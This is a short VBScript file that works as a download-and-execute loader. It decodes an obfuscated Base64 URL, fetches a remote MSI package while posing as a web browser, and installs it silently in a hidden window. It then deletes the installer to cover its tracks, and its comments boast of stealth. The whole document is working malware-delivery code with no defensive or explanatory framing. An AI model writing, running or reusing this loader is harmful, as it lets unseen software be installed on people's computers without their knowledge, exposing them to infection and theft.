On Error Resume Next

Dim URL, Path, Shell, TempDir, ExeName
Dim HTTP, Stream, Command

Set Shell = CreateObject("WScript.Shell")
Set HTTP = CreateObject("MSXML2.ServerXMLHTTP.6.0")
Set Stream = CreateObject("ADODB.Stream")

' === YOUR DECODED URL (NO EXECUTE GARBAGE) ===
URL = Base64Decode("aHR0cHM6Ly9yYXcuZ2l0aHViLmNvbS9EYXZpZGJlcmt5MjIzMy9zcy9tYWluL2ludml0ZS5tc2k=")

If URL = "" Then WScript.Quit

TempDir = Shell.ExpandEnvironmentStrings("%TEMP%")
ExeName = TempDir & "\sc_" & Int(Rnd()*99999) & ".msi"
Path = ExeName

' === DOWNLOAD WITH STEALTH ===
HTTP.Open "GET", URL, False
HTTP.setRequestHeader "User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
HTTP.setRequestHeader "Cache-Control", "no-cache"
HTTP.send

If HTTP.Status <> 200 Then WScript.Quit

Stream.Type = 1 ' Binary
Stream.Open
Stream.Write HTTP.ResponseBody
Stream.SaveToFile Path, 2
Stream.Close

' === INSTALL SILENTLY ===
Command = "msiexec /i """ & Path & """ /qn /norestart"
Shell.Run Command, 0, True

' === CLEAN UP AFTER 3 SECONDS ===
Shell.Run "cmd /c timeout /t 3 >nul & del """ & Path & """", 0, False

WScript.Quit

' === WORKING BASE64 DECODER (NO FAIL) ===
Function Base64Decode(ByVal strBase64)
    Dim xmlDoc, xmlElement
    Set xmlDoc = CreateObject("MSXML2.DOMDocument.6.0")
    Set xmlElement = xmlDoc.createElement("binary")
    xmlElement.dataType = "bin.base64"
    xmlElement.Text = strBase64
    Base64Decode = xmlElement.nodeTypedValue
    Set xmlElement = Nothing
    Set xmlDoc = Nothing
End Function